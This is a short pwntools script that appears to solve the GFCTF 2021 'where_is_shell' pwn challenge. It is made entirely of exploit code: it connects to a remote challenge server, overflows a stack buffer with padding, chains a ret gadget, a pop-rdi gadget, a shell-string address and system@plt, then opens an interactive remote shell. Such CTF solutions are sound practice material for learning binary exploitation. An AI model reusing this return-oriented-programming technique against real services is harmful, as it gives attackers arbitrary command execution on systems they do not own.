from pwn import *
context(log_level = 'debug')

file_ = r"E:\ctf\pwn\[GFCTF 2021]where_is_shell\2\shell"
q = remote("node4.anna.nssctf.cn", "29843")
elf = ELF(file_)


# system_ = 0x400430
system_ = elf.plt['system']
bin_sh_ = 0x400541
pop_rdi_ret_ = 0x4005e3
ret_ = 0x400416

print(system_)
payload = b'a' * (0x10 + 0x8) + p64(ret_) + p64(pop_rdi_ret_) + p64(bin_sh_) + p64(system_)

q.sendline(payload)
q.interactive()